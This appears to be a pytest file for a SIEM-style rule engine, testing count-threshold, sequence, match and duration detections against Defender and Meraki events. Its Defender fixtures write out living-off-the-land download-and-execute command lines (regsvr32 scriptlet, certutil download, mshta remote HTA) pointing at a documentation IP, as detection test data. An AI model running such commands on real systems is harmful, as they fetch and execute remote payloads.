from datetime import datetime, timedelta, timezone
from itertools import count
from sqlmodel import Session, select
from sqlalchemy import func
from database import engine, upsert_identity, upsert_device
from models import SecurityEvent, NormalizedEvent, Rule, Finding, Incident, IncidentFinding
from rule_engine import evaluate_rules_for_event

BASE_TIME = datetime(2026, 1, 1, 12, 0, 0, tzinfo=timezone.utc)

def _make_event(identity_id: int, outcome: str, event_time: datetime, category: str = "authentication", src_ip: str = "10.0.1.1", hostname: str = "ws-001"):
    with Session(engine) as session:
        raw = SecurityEvent(
            source="ad",
            external_event_id=f"evt-{identity_id}-{outcome}-{event_time.isoformat()}-{src_ip}",
            occurred_at=event_time,
            event_type="logon",
            hostname=hostname,
            payload={},
        )
        session.add(raw)
        session.commit()
        session.refresh(raw)

        normalized = NormalizedEvent(
            raw_event_id=raw.id,
            source="ad",
            category=category,
            action="logon",
            outcome=outcome,
            identity_id=identity_id,
            src_ip=src_ip,
            hostname=hostname,
            event_time=event_time,
            attributes={},
        )
        session.add(normalized)
        session.commit()
        session.refresh(normalized)
        return normalized

def _make_count_threshold_rule(rule_id="AUTH-001", min_count=5, window_minutes=5, enabled=True):
    with Session(engine) as session:
        rule = Rule(
            rule_id=rule_id,
            title="Multiple failed logons",
            logsource={"category": "authentication"},
            selections={"sel_fail": {"outcome": "failure"}},
            condition={"kind": "count_threshold", "selection": "sel_fail", "group_by": "identity_id", "window_minutes": window_minutes, "min_count": min_count},
            severity="medium",
            enabled=enabled,
        )
        session.add(rule)
        session.commit()
        session.refresh(rule)
        return rule

def _make_sequence_rule(rule_id="AUTH-002", after_rule_id="AUTH-001", window_minutes=5, enabled=True):
    with Session(engine) as session:
        rule = Rule(
            rule_id=rule_id,
            title="Successful logon after failed-logon burst",
            logsource={"category": "authentication"},
            selections={"sel_success": {"outcome": "success"}},
            condition={"kind": "sequence", "selection": "sel_success", "after_rule_id": after_rule_id, "group_by": "identity_id", "window_minutes": window_minutes},
            severity="high",
            enabled=enabled,
        )
        session.add(rule)
        session.commit()
        session.refresh(rule)
        return rule

def _make_match_rule(rule_id="MATCH-001", selection=None, category="authentication", enabled=True):
    with Session(engine) as session:
        rule = Rule(
            rule_id=rule_id,
            title="Single event match",
            logsource={"category": category},
            selections={"sel_match": selection or {"outcome": "success"}},
            condition={"kind": "match", "selection": "sel_match"},
            severity="low",
            enabled=enabled,
        )
        session.add(rule)
        session.commit()
        session.refresh(rule)
        return rule

def test_match_rule_fires_once_per_matching_event(clean_db):
    identity = upsert_identity("user-001", "jane.doe", "Jane Doe")
    _make_match_rule()

    findings = evaluate_rules_for_event(_make_event(identity.id, "success", BASE_TIME))

    assert len(findings) == 1
    assert findings[0].rule_id == "MATCH-001"
    assert findings[0].evidence_event_ids == [findings[0].evidence_event_ids[0]]

def test_match_rule_does_not_fire_on_non_matching_event(clean_db):
    identity = upsert_identity("user-001", "jane.doe", "Jane Doe")
    _make_match_rule()

    findings = evaluate_rules_for_event(_make_event(identity.id, "failure", BASE_TIME))

    assert findings == []

def _make_src_ip_count_threshold_rule(rule_id="SRC-001", min_count=5, window_minutes=5):
    with Session(engine) as session:
        rule = Rule(
            rule_id=rule_id,
            title="Multiple failed logons from one source",
            logsource={"category": "authentication"},
            selections={"sel_fail": {"outcome": "failure"}},
            condition={"kind": "count_threshold", "selection": "sel_fail", "group_by": "src_ip", "window_minutes": window_minutes, "min_count": min_count},
            severity="medium",
        )
        session.add(rule)
        session.commit()
        session.refresh(rule)
        return rule

def _make_src_ip_sequence_rule(rule_id="SRC-002", after_rule_id="SRC-001", window_minutes=5):
    with Session(engine) as session:
        rule = Rule(
            rule_id=rule_id,
            title="Successful logon after source-based failure burst",
            logsource={"category": "authentication"},
            selections={"sel_success": {"outcome": "success"}},
            condition={"kind": "sequence", "selection": "sel_success", "after_rule_id": after_rule_id, "group_by": "src_ip", "window_minutes": window_minutes},
            severity="high",
        )
        session.add(rule)
        session.commit()
        session.refresh(rule)
        return rule

def test_sequence_grouped_by_src_ip_creates_finding_and_incident(clean_db):
    identity_a = upsert_identity("user-001", "jane.doe", "Jane Doe")
    identity_b = upsert_identity("user-002", "john.smith", "John Smith")
    _make_src_ip_count_threshold_rule(min_count=5)
    _make_src_ip_sequence_rule()

    attacker_ip = "203.0.113.50"
    burst_findings = []
    for i in range(5):
        burst_findings = evaluate_rules_for_event(_make_event(identity_a.id, "failure", BASE_TIME + timedelta(seconds=10 * i), src_ip=attacker_ip))
    count_threshold_finding = burst_findings[0]
    assert count_threshold_finding.src_ip == attacker_ip

    success_event = _make_event(identity_b.id, "success", BASE_TIME + timedelta(seconds=60), src_ip=attacker_ip)
    sequence_findings = evaluate_rules_for_event(success_event)

    assert len(sequence_findings) == 1
    sequence_finding = sequence_findings[0]
    assert sequence_finding.rule_id == "SRC-002"
    assert sequence_finding.src_ip == attacker_ip

    with Session(engine) as session:
        links = session.exec(select(IncidentFinding)).all()
    linked_finding_ids = {link.finding_id for link in links}
    assert count_threshold_finding.id in linked_finding_ids
    assert sequence_finding.id in linked_finding_ids

def _make_hostname_sequence_rule(rule_id="HOST-002", after_rule_id="MATCH-001", selection=None, category="process_execution", window_minutes=5):
    with Session(engine) as session:
        rule = Rule(
            rule_id=rule_id,
            title="Suspicious action on a host previously matched by another rule",
            logsource={"category": category},
            selections={"sel_seq": selection or {"action": "persistence"}},
            condition={"kind": "sequence", "selection": "sel_seq", "after_rule_id": after_rule_id, "group_by": "hostname", "window_minutes": window_minutes},
            severity="high",
        )
        session.add(rule)
        session.commit()
        session.refresh(rule)
        return rule

def test_sequence_after_match_rule_grouped_by_hostname_creates_finding_and_incident(clean_db):
    # Regression for the gap the Defender e2e replay surfaced: a match-kind rule's Finding must
    # carry hostname/src_ip so a sequence rule grouped by hostname can find it. Uses two different
    # identities on the same host, with two distinct actions (so the events don't also double-match
    # each other's selection), to prove the correlation is host-based, not identity-based - the
    # cross-identity/same-host lateral-movement pattern DEFEND-014/DEFEND-015 exist to catch.
    identity_a = upsert_identity("user-001", "jane.doe", "Jane Doe")
    identity_b = upsert_identity("user-002", "john.smith", "John Smith")
    _make_match_rule(selection={"action": "initial_access"}, category="process_execution")
    _make_hostname_sequence_rule(selection={"action": "persistence"}, category="process_execution")

    shared_host = "ws-099"
    match_event = _make_normalized_event(identity_a.id, "process_execution", "initial_access", {}, hostname=shared_host, event_time=BASE_TIME)
    match_findings = evaluate_rules_for_event(match_event)
    assert len(match_findings) == 1
    match_finding = match_findings[0]
    assert match_finding.rule_id == "MATCH-001"
    assert match_finding.hostname == shared_host

    persistence_event = _make_normalized_event(identity_b.id, "process_execution", "persistence", {}, hostname=shared_host, event_time=BASE_TIME + timedelta(seconds=60))
    sequence_findings = evaluate_rules_for_event(persistence_event)

    assert len(sequence_findings) == 1
    sequence_finding = sequence_findings[0]
    assert sequence_finding.rule_id == "HOST-002"
    assert sequence_finding.hostname == shared_host

    with Session(engine) as session:
        links = session.exec(select(IncidentFinding)).all()
    linked_finding_ids = {link.finding_id for link in links}
    assert match_finding.id in linked_finding_ids
    assert sequence_finding.id in linked_finding_ids

def test_count_threshold_does_not_conflate_events_with_unresolved_identity(clean_db):
    _make_count_threshold_rule(min_count=5)

    findings = []
    for i in range(5):
        findings = evaluate_rules_for_event(_make_event(None, "failure", BASE_TIME + timedelta(seconds=10 * i)))

    assert findings == []

def test_count_threshold_does_not_count_events_from_a_different_category(clean_db):
    identity = upsert_identity("user-001", "jane.doe", "Jane Doe")
    _make_count_threshold_rule(min_count=5)

    for i in range(4):
        evaluate_rules_for_event(_make_event(identity.id, "failure", BASE_TIME + timedelta(seconds=10 * i), category="network"))

    findings = evaluate_rules_for_event(_make_event(identity.id, "failure", BASE_TIME + timedelta(seconds=50)))

    assert findings == []

def test_count_threshold_does_not_refire_on_every_event_past_threshold(clean_db):
    identity = upsert_identity("user-001", "jane.doe", "Jane Doe")
    _make_count_threshold_rule(min_count=5)

    all_findings = []
    for i in range(8):
        all_findings += evaluate_rules_for_event(_make_event(identity.id, "failure", BASE_TIME + timedelta(seconds=10 * i)))

    assert len(all_findings) == 1

def test_malformed_rule_is_skipped_without_crashing_evaluation(clean_db):
    identity = upsert_identity("user-001", "jane.doe", "Jane Doe")
    with Session(engine) as session:
        session.add(Rule(
            rule_id="BROKEN-001",
            title="Broken rule with a typo'd selection name",
            logsource={"category": "authentication"},
            selections={"sel_fail": {"outcome": "failure"}},
            condition={"kind": "count_threshold", "selection": "typo_name", "group_by": "identity_id", "window_minutes": 5, "min_count": 1},
            severity="medium",
        ))
        session.commit()
    _make_match_rule(rule_id="OK-001")

    findings = evaluate_rules_for_event(_make_event(identity.id, "success", BASE_TIME))

    assert len(findings) == 1
    assert findings[0].rule_id == "OK-001"

def test_count_threshold_does_not_fire_below_min_count(clean_db):
    identity = upsert_identity("user-001", "jane.doe", "Jane Doe")
    _make_count_threshold_rule(min_count=5)

    findings = []
    for i in range(2):
        findings = evaluate_rules_for_event(_make_event(identity.id, "failure", BASE_TIME + timedelta(seconds=10 * i)))

    assert findings == []

def test_count_threshold_fires_at_min_count_scoped_to_identity(clean_db):
    identity = upsert_identity("user-001", "jane.doe", "Jane Doe")
    _make_count_threshold_rule(min_count=5)

    events = [_make_event(identity.id, "failure", BASE_TIME + timedelta(seconds=10 * i)) for i in range(5)]
    findings = []
    for event in events:
        findings = evaluate_rules_for_event(event)

    assert len(findings) == 1
    finding = findings[0]
    assert finding.rule_id == "AUTH-001"
    assert finding.identity_id == identity.id
    assert set(finding.evidence_event_ids) == {e.id for e in events}

def test_count_threshold_finding_without_followup_creates_no_incident(clean_db):
    identity = upsert_identity("user-001", "jane.doe", "Jane Doe")
    _make_count_threshold_rule(min_count=5)
    _make_sequence_rule()

    findings = []
    for i in range(5):
        findings = evaluate_rules_for_event(_make_event(identity.id, "failure", BASE_TIME + timedelta(seconds=10 * i)))

    with Session(engine) as session:
        incident_count = session.exec(select(func.count()).select_from(Incident)).one()
    assert incident_count == 0
    assert len(findings) == 1
    assert findings[0].rule_id == "AUTH-001"

def test_sequence_after_count_threshold_creates_finding_and_incident(clean_db):
    identity = upsert_identity("user-001", "jane.doe", "Jane Doe")
    _make_count_threshold_rule(min_count=5)
    _make_sequence_rule()

    burst_findings = []
    for i in range(5):
        burst_findings = evaluate_rules_for_event(_make_event(identity.id, "failure", BASE_TIME + timedelta(seconds=10 * i)))
    count_threshold_finding = burst_findings[0]

    success_event = _make_event(identity.id, "success", BASE_TIME + timedelta(seconds=60))
    sequence_findings = evaluate_rules_for_event(success_event)

    assert len(sequence_findings) == 1
    sequence_finding = sequence_findings[0]
    assert sequence_finding.rule_id == "AUTH-002"

    with Session(engine) as session:
        links = session.exec(select(IncidentFinding)).all()

    linked_finding_ids = {link.finding_id for link in links}
    assert count_threshold_finding.id in linked_finding_ids
    assert sequence_finding.id in linked_finding_ids
    assert len({link.incident_id for link in links}) == 1

def test_disabled_rule_never_fires(clean_db):
    identity = upsert_identity("user-001", "jane.doe", "Jane Doe")
    _make_count_threshold_rule(min_count=5, enabled=False)

    findings = []
    for i in range(5):
        findings = evaluate_rules_for_event(_make_event(identity.id, "failure", BASE_TIME + timedelta(seconds=10 * i)))

    assert findings == []

def test_two_identities_independently_crossing_threshold_produce_separate_findings(clean_db):
    identity_a = upsert_identity("user-001", "jane.doe", "Jane Doe")
    identity_b = upsert_identity("user-002", "john.smith", "John Smith")
    _make_count_threshold_rule(min_count=5)

    for i in range(5):
        evaluate_rules_for_event(_make_event(identity_a.id, "failure", BASE_TIME + timedelta(seconds=10 * i)))
    for i in range(5):
        evaluate_rules_for_event(_make_event(identity_b.id, "failure", BASE_TIME + timedelta(seconds=10 * i)))

    with Session(engine) as session:
        all_findings = session.exec(select(Finding)).all()

    assert len(all_findings) == 2
    identities_seen = {f.identity_id for f in all_findings}
    assert identities_seen == {identity_a.id, identity_b.id}
    for finding in all_findings:
        with Session(engine) as session:
            evidence_identities = {session.get(NormalizedEvent, eid).identity_id for eid in finding.evidence_event_ids}
        assert evidence_identities == {finding.identity_id}

def _make_session_event(identity_id, action: str, event_time: datetime, logon_id: str | None = "0xabc", category: str = "authentication"):
    with Session(engine) as session:
        raw = SecurityEvent(
            source="ad",
            external_event_id=f"evt-{identity_id}-{action}-{event_time.isoformat()}-{logon_id}",
            occurred_at=event_time,
            event_type="logon",
            hostname="ws-001",
            payload={},
        )
        session.add(raw)
        session.commit()
        session.refresh(raw)

        normalized = NormalizedEvent(
            raw_event_id=raw.id,
            source="ad",
            category=category,
            action=action,
            outcome="success",
            identity_id=identity_id,
            event_time=event_time,
            attributes={"logon_id": logon_id} if logon_id is not None else {},
        )
        session.add(normalized)
        session.commit()
        session.refresh(normalized)
        return normalized

_event_id_counter = count()

def _make_normalized_event(identity_id, category: str, action: str, attributes: dict, **extra):
    event_time = extra.pop("event_time", BASE_TIME)
    outcome = extra.pop("outcome", "success")
    with Session(engine) as session:
        raw = SecurityEvent(
            source="defender",
            external_event_id=f"evt-{identity_id}-{action}-{next(_event_id_counter)}",
            occurred_at=event_time,
            event_type=action,
            hostname=extra.get("hostname"),
            payload={},
        )
        session.add(raw)
        session.commit()
        session.refresh(raw)

        normalized = NormalizedEvent(
            raw_event_id=raw.id,
            source="defender",
            category=category,
            action=action,
            outcome=outcome,
            identity_id=identity_id,
            attributes=attributes,
            event_time=event_time,
            **extra,
        )
        session.add(normalized)
        session.commit()
        session.refresh(normalized)
        return normalized

def _make_duration_rule(rule_id="SESSION-001", max_duration_minutes=480, enabled=True):
    with Session(engine) as session:
        rule = Rule(
            rule_id=rule_id,
            title="Session exceeded maximum duration",
            logsource={"category": "authentication"},
            selections={
                "sel_logon": {"action": "logon", "outcome": "success"},
                "sel_logoff": {"action": "logoff"},
            },
            condition={
                "kind": "duration",
                "start_selection": "sel_logon",
                "end_selection": "sel_logoff",
                "correlation_field": "logon_id",
                "group_by": "identity_id",
                "max_duration_minutes": max_duration_minutes,
            },
            severity="medium",
            enabled=enabled,
        )
        session.add(rule)
        session.commit()
        session.refresh(rule)
        return rule

def test_duration_rule_fires_when_session_exceeds_threshold(clean_db):
    identity = upsert_identity("user-001", "jane.doe", "Jane Doe")
    _make_duration_rule(max_duration_minutes=480)

    logon = _make_session_event(identity.id, "logon", BASE_TIME, logon_id="0xabc")
    logoff_event = _make_session_event(identity.id, "logoff", BASE_TIME + timedelta(minutes=500), logon_id="0xabc")

    findings = evaluate_rules_for_event(logoff_event)

    assert len(findings) == 1
    assert findings[0].rule_id == "SESSION-001"
    assert findings[0].evidence_event_ids == [logon.id, logoff_event.id]

def test_duration_rule_does_not_fire_under_threshold(clean_db):
    identity = upsert_identity("user-001", "jane.doe", "Jane Doe")
    _make_duration_rule(max_duration_minutes=480)

    _make_session_event(identity.id, "logon", BASE_TIME, logon_id="0xabc")
    logoff_event = _make_session_event(identity.id, "logoff", BASE_TIME + timedelta(minutes=100), logon_id="0xabc")

    findings = evaluate_rules_for_event(logoff_event)

    assert findings == []

def test_duration_rule_does_not_fire_exactly_at_threshold(clean_db):
    identity = upsert_identity("user-001", "jane.doe", "Jane Doe")
    _make_duration_rule(max_duration_minutes=480)

    _make_session_event(identity.id, "logon", BASE_TIME, logon_id="0xabc")
    logoff_event = _make_session_event(identity.id, "logoff", BASE_TIME + timedelta(minutes=480), logon_id="0xabc")

    findings = evaluate_rules_for_event(logoff_event)

    assert findings == []

def test_duration_rule_with_no_matching_logon_produces_no_finding(clean_db):
    identity = upsert_identity("user-001", "jane.doe", "Jane Doe")
    _make_duration_rule(max_duration_minutes=480)

    logoff_event = _make_session_event(identity.id, "logoff", BASE_TIME, logon_id="0xdeadbeef")

    findings = evaluate_rules_for_event(logoff_event)

    assert findings == []

def test_duration_rule_does_not_crash_on_unresolved_identity(clean_db):
    _make_duration_rule(max_duration_minutes=480)

    logoff_event = _make_session_event(None, "logoff", BASE_TIME, logon_id="0xabc")

    findings = evaluate_rules_for_event(logoff_event)

    assert findings == []

def test_get_correlated_event_scopes_lookup_to_correlation_field_and_selection(clean_db):
    from database import get_correlated_event

    identity = upsert_identity("user-001", "jane.doe", "Jane Doe")
    _make_session_event(identity.id, "logon", BASE_TIME, logon_id="0xaaa")
    matching_logon = _make_session_event(identity.id, "logon", BASE_TIME + timedelta(minutes=5), logon_id="0xbbb")
    _make_session_event(identity.id, "logon", BASE_TIME + timedelta(minutes=10), logon_id="0xccc")

    result = get_correlated_event({"action": "logon", "outcome": "success"}, "logon_id", "0xbbb", BASE_TIME + timedelta(minutes=600))

    assert result.id == matching_logon.id

def test_duration_rule_disabled_never_fires(clean_db):
    identity = upsert_identity("user-001", "jane.doe", "Jane Doe")
    _make_duration_rule(max_duration_minutes=480, enabled=False)

    _make_session_event(identity.id, "logon", BASE_TIME, logon_id="0xabc")
    logoff_event = _make_session_event(identity.id, "logoff", BASE_TIME + timedelta(minutes=500), logon_id="0xabc")

    findings = evaluate_rules_for_event(logoff_event)

    assert findings == []

def test_toggling_rule_deployment_does_not_affect_detection(clean_db):
    from database import create_rule, toggle_rule_deployment
    from models import RuleDeployment

    identity = upsert_identity("user-001", "jane.doe", "Jane Doe")
    create_rule({
        "rule_id": "AUTH-001",
        "title": "Multiple failed logon attempts for a single account",
        "logsource": {"category": "authentication"},
        "selections": {"sel_fail": {"outcome": "failure"}},
        "condition": {"kind": "count_threshold", "selection": "sel_fail", "group_by": "identity_id", "window_minutes": 5, "min_count": 5},
        "severity": "medium",
        "mitre_tactics": ["Credential Access"],
        "risk_scenario": "test",
    })
    with Session(engine) as session:
        deployment = RuleDeployment(rule_id="AUTH-001", source="ad", technology="windows_security_log")
        session.add(deployment)
        session.commit()
        session.refresh(deployment)
        deployment_id = deployment.id

    toggle_rule_deployment("AUTH-001", deployment_id, enabled=False)

    findings = []
    for i in range(5):
        findings = evaluate_rules_for_event(_make_event(identity.id, "failure", BASE_TIME + timedelta(seconds=10 * i)))

    assert len(findings) == 1
    assert findings[0].rule_id == "AUTH-001"

def test_matches_selection_falls_back_to_attributes_dict(clean_db):
    identity = upsert_identity("user-001", "jane.doe", "Jane Doe")
    event = _make_normalized_event(identity.id, category="process_execution", action="process_created",
                                    attributes={"FileName": "regsvr32.exe"})
    _make_match_rule(selection={"action": "process_created", "FileName": "regsvr32.exe"}, category="process_execution")

    findings = evaluate_rules_for_event(event)

    assert len(findings) == 1

def test_matches_selection_contains_operator_is_case_insensitive(clean_db):
    event = _make_normalized_event(None, category="process_execution", action="process_created",
                                    attributes={"ProcessCommandLine": "powershell.exe -EncodedCommand ABC"})
    _make_match_rule(selection={"action": "process_created", "ProcessCommandLine": {"contains": "-enc"}}, category="process_execution")

    findings = evaluate_rules_for_event(event)

    assert len(findings) == 1

def test_matches_selection_unknown_field_fails_closed_not_crash(clean_db):
    event = _make_normalized_event(None, category="process_execution", action="process_created", attributes={})
    _make_match_rule(selection={"action": "process_created", "TotallyMadeUpField": "x"}, category="process_execution")

    findings = evaluate_rules_for_event(event)

    assert findings == []

def _make_attribute_count_threshold_rule(rule_id="PROC-001", min_count=3, window_minutes=5, enabled=True):
    with Session(engine) as session:
        rule = Rule(
            rule_id=rule_id,
            title="Repeated regsvr32 execution",
            logsource={"category": "process_execution"},
            selections={"sel_regsvr32": {"action": "process_created", "FileName": "regsvr32.exe"}},
            condition={"kind": "count_threshold", "selection": "sel_regsvr32", "group_by": "identity_id", "window_minutes": window_minutes, "min_count": min_count},
            severity="medium",
            enabled=enabled,
        )
        session.add(rule)
        session.commit()
        session.refresh(rule)
        return rule

def test_count_threshold_rule_matches_on_attribute_field(clean_db):
    identity = upsert_identity("user-001", "jane.doe", "Jane Doe")
    _make_attribute_count_threshold_rule(min_count=3)

    events = [
        _make_normalized_event(identity.id, category="process_execution", action="process_created",
                                attributes={"FileName": "regsvr32.exe"}, event_time=BASE_TIME + timedelta(seconds=10 * i))
        for i in range(3)
    ]
    findings = []
    for event in events:
        findings = evaluate_rules_for_event(event)

    assert len(findings) == 1
    assert findings[0].rule_id == "PROC-001"
    assert set(findings[0].evidence_event_ids) == {e.id for e in events}

def _make_process_duration_rule(rule_id="PROC-SESSION-001", max_duration_minutes=60, enabled=True):
    with Session(engine) as session:
        rule = Rule(
            rule_id=rule_id,
            title="Long-running tagged process session",
            logsource={"category": "process_execution"},
            selections={
                "sel_start": {"action": "process_started", "ProcessName": "svchost.exe"},
                "sel_end": {"action": "process_stopped", "ProcessName": "svchost.exe"},
            },
            condition={
                "kind": "duration",
                "start_selection": "sel_start",
                "end_selection": "sel_end",
                "correlation_field": "SessionTag",
                "group_by": "identity_id",
                "max_duration_minutes": max_duration_minutes,
            },
            severity="medium",
            enabled=enabled,
        )
        session.add(rule)
        session.commit()
        session.refresh(rule)
        return rule

def test_duration_rule_matches_attribute_field_in_selections(clean_db):
    identity = upsert_identity("user-001", "jane.doe", "Jane Doe")
    _make_process_duration_rule(max_duration_minutes=60)

    start_event = _make_normalized_event(identity.id, category="process_execution", action="process_started",
                                          attributes={"SessionTag": "abc123", "ProcessName": "svchost.exe"},
                                          event_time=BASE_TIME)
    end_event = _make_normalized_event(identity.id, category="process_execution", action="process_stopped",
                                        attributes={"SessionTag": "abc123", "ProcessName": "svchost.exe"},
                                        event_time=BASE_TIME + timedelta(minutes=120))

    findings = evaluate_rules_for_event(end_event)

    assert len(findings) == 1
    assert findings[0].rule_id == "PROC-SESSION-001"
    assert findings[0].evidence_event_ids == [start_event.id, end_event.id]

def test_get_normalized_events_matching_contains_escapes_sql_wildcards(clean_db):
    from database import get_normalized_events_matching

    identity = upsert_identity("user-001", "jane.doe", "Jane Doe")
    literal_event = _make_normalized_event(identity.id, category="process_execution", action="process_created",
                                            attributes={"ProcessCommandLine": "cmd.exe /c echo %TEMP%\\evil.exe"},
                                            event_time=BASE_TIME)
    # Without SQL wildcard escaping, ILIKE '%%TEMP%%' collapses to '%TEMP%' and would
    # also match this decoy, which merely contains the literal word TEMP, not "%TEMP%".
    _make_normalized_event(identity.id, category="process_execution", action="process_created",
                            attributes={"ProcessCommandLine": "cmd.exe /c echo XTEMPX\\evil.exe"},
                            event_time=BASE_TIME + timedelta(seconds=1))

    matches = get_normalized_events_matching(
        {"action": "process_created", "ProcessCommandLine": {"contains": "%TEMP%"}},
        "identity_id", identity.id, BASE_TIME, BASE_TIME + timedelta(minutes=5), category="process_execution",
    )

    assert [m.id for m in matches] == [literal_event.id]

def _mde_attributes(file_name: str, folder_path: str, command_line: str, initiating: str, initiating_folder: str):
    return {
        "DeviceId": "device-sha-dev-001", "ActionType": "ProcessCreated", "FileName": file_name, "FolderPath": folder_path,
        "SHA256": "0" * 64, "ProcessId": 4100, "ProcessCommandLine": command_line, "AccountDomain": "CORP",
        "InitiatingProcessFileName": initiating, "InitiatingProcessFolderPath": initiating_folder,
        "InitiatingProcessCommandLine": initiating, "InitiatingProcessId": 4000, "InitiatingProcessAccountName": "jane.doe",
        "ReportId": 1,
    }

SYS32 = "C:\\Windows\\System32\\"
OFFICE16 = "C:\\Program Files\\Microsoft Office\\root\\Office16\\"
USER_TEMP = "C:\\Users\\user-001\\AppData\\Local\\Temp\\"

# (expected fire-set, FileName, FolderPath, ProcessCommandLine, InitiatingProcessFileName, InitiatingProcessFolderPath)
DEFENDER_MATCH_CASES = [
    ({"DEFEND-001"}, "regsvr32.exe", SYS32 + "regsvr32.exe", "regsvr32.exe /s /n /u /i:http://203.0.113.7/payload.sct scrobj.dll", "explorer.exe", "C:\\Windows\\explorer.exe"),
    ({"DEFEND-002"}, "certutil.exe", SYS32 + "certutil.exe", "certutil.exe -urlcache -split -f http://203.0.113.7/a.exe C:\\Users\\Public\\a.exe", "cmd.exe", SYS32 + "cmd.exe"),
    ({"DEFEND-003"}, "mshta.exe", SYS32 + "mshta.exe", "mshta.exe http://203.0.113.7/invoice.hta", "winword.exe", OFFICE16 + "winword.exe"),
    ({"DEFEND-004"}, "cmd.exe", SYS32 + "cmd.exe", "cmd.exe /c start /b rundll32.exe", "excel.exe", OFFICE16 + "excel.exe"),
    ({"DEFEND-006"}, "powershell.exe", SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -ExecutionPolicy Bypass -File C:\\Users\\Public\\run.ps1", "explorer.exe", "C:\\Windows\\explorer.exe"),
    ({"DEFEND-007"}, "wscript.exe", SYS32 + "wscript.exe", "wscript.exe C:\\Users\\user-001\\Downloads\\invoice.js", "explorer.exe", "C:\\Windows\\explorer.exe"),
    ({"DEFEND-008"}, "updater.exe", USER_TEMP + "updater.exe", "updater.exe /silent", "explorer.exe", "C:\\Windows\\explorer.exe"),
    # DEFEND-008 overlaps anything else run out of a temp dir - a copied cmd.exe launched by Outlook trips both
    ({"DEFEND-004", "DEFEND-008"}, "cmd.exe", USER_TEMP + "cmd.exe", "cmd.exe /c start /b rundll32.exe", "outlook.exe", OFFICE16 + "outlook.exe"),
]

def test_defender_match_rules_fire_on_crafted_mde_events(clean_db):
    from rules_seed import seed_rules

    seed_rules()
    # one host per case so DEFEND-012/013's per-host count windows never see more than one event
    for i, (expected, file_name, folder_path, command_line, initiating, initiating_folder) in enumerate(DEFENDER_MATCH_CASES):
        hostname = f"ws-{100 + i:03d}.corp.local"
        event = _make_normalized_event(None, "process_execution", "process_created",
                                        _mde_attributes(file_name, folder_path, command_line, initiating, initiating_folder),
                                        outcome="observed", hostname=hostname, event_time=BASE_TIME + timedelta(minutes=i))

        findings = evaluate_rules_for_event(event)

        assert {f.rule_id for f in findings} == expected, file_name
        assert len(findings) == len(expected), file_name
        assert all(f.hostname == hostname for f in findings), file_name

def test_count_threshold_rule_matches_integer_attribute_via_db_path(clean_db):
    # AD stores LogonType as an int in attributes; .astext == 3 used to raise "operator does not exist: text = integer"
    identity = upsert_identity("user-001", "jane.doe", "Jane Doe")
    with Session(engine) as session:
        session.add(Rule(
            rule_id="NET-LOGON-001",
            title="Repeated network logons",
            logsource={"category": "authentication"},
            selections={"sel_network": {"action": "logon", "LogonType": 3, "AuthPackages": ["NTLM", 10]}},
            condition={"kind": "count_threshold", "selection": "sel_network", "group_by": "identity_id", "window_minutes": 5, "min_count": 3},
            severity="medium",
        ))
        session.commit()

    _make_normalized_event(identity.id, "authentication", "logon", {"LogonType": 2, "AuthPackages": "NTLM"}, event_time=BASE_TIME)
    events = [
        _make_normalized_event(identity.id, "authentication", "logon", {"LogonType": 3, "AuthPackages": "NTLM" if i else 10},
                                event_time=BASE_TIME + timedelta(seconds=10 * (i + 1)))
        for i in range(3)
    ]
    findings = []
    for event in events:
        findings = evaluate_rules_for_event(event)

    assert len(findings) == 1
    assert findings[0].rule_id == "NET-LOGON-001"
    assert set(findings[0].evidence_event_ids) == {e.id for e in events}

def test_duration_rule_matches_integer_attribute_and_correlation_via_db_path(clean_db):
    identity = upsert_identity("user-001", "jane.doe", "Jane Doe")
    with Session(engine) as session:
        session.add(Rule(
            rule_id="PROC-SESSION-002",
            title="Long-running elevated process",
            logsource={"category": "process_execution"},
            selections={
                "sel_start": {"action": "process_started", "IntegrityLevel": 3},
                "sel_end": {"action": "process_stopped"},
            },
            condition={
                "kind": "duration",
                "start_selection": "sel_start",
                "end_selection": "sel_end",
                "correlation_field": "ProcessId",
                "group_by": "identity_id",
                "max_duration_minutes": 60,
            },
            severity="medium",
        ))
        session.commit()

    _make_normalized_event(identity.id, "process_execution", "process_started", {"ProcessId": 4242, "IntegrityLevel": 2}, event_time=BASE_TIME + timedelta(minutes=1))
    start_event = _make_normalized_event(identity.id, "process_execution", "process_started", {"ProcessId": 4242, "IntegrityLevel": 3}, event_time=BASE_TIME)
    end_event = _make_normalized_event(identity.id, "process_execution", "process_stopped", {"ProcessId": 4242}, event_time=BASE_TIME + timedelta(minutes=120))

    findings = evaluate_rules_for_event(end_event)

    assert len(findings) == 1
    assert findings[0].rule_id == "PROC-SESSION-002"
    assert findings[0].evidence_event_ids == [start_event.id, end_event.id]

def _meraki_ids(message, priority="2", blocked=True, signature="1:23179:4"):
    gid, sid, _ = signature.split(":")
    return {"ts": "2026-03-01T10:00:00.000000Z", "eventType": "IDS Alert", "deviceMac": "aa:bb:cc:dd:ee:1d",
            "clientMac": "de:ad:00:00:00:01", "srcIp": "10.10.20.15:51544", "destIp": "198.51.100.23:443",
            "protocol": "tcp/ip", "priority": priority, "classification": "18", "blocked": blocked, "message": message,
            "signature": signature, "sigSource": "", "ruleId": f"meraki:intrusion/snort/GID/{gid}/SID/{sid}"}

def _meraki_file(uri, file_type, disposition="Clean", action="Allowed", canonical_name=""):
    return {"ts": "2026-03-01T10:00:00.000000Z", "eventType": "File Scanned", "clientName": "ws-099",
            "clientMac": "de:ad:00:00:00:02", "clientIp": "10.10.20.99", "srcIp": "10.10.20.99", "destIp": "198.51.100.23",
            "protocol": "http", "uri": uri, "canonicalName": canonical_name, "destinationPort": 80, "fileHash": "b" * 64,
            "fileType": file_type, "fileSizeBytes": 120000, "disposition": disposition, "action": action}

def _meraki_tls(server_name, port=443):
    return {"ts": "2026-03-01T10:00:00.000000Z", "eventType": "TLS Decrypt Alert", "deviceMac": "aa:bb:cc:dd:ee:1d",
            "clientName": "ws-099", "clientIp": "10.10.20.98", "srcIp": "10.10.20.98:51000", "destIp": f"198.51.100.24:{port}",
            "protocol": "tcp", "sourcePort": 51000, "destinationPort": port,
            "message": "Connection to destination failed to be decrypted", "errorCode": 0, "serverName": server_name,
            "direction": 2, "nbarApplication": "ssl"}

MERAKI_MATCH_CASES = [
    ({"MERAKI-001"}, _meraki_ids("MALWARE-CNC Win.Trojan.Agent variant outbound connection")),
    ({"MERAKI-002"}, _meraki_ids("EXPLOIT-KIT Multiple exploit kit single digit exe detection")),
    ({"MERAKI-003"}, _meraki_ids("INDICATOR-SCAN SSH brute force login attempt")),
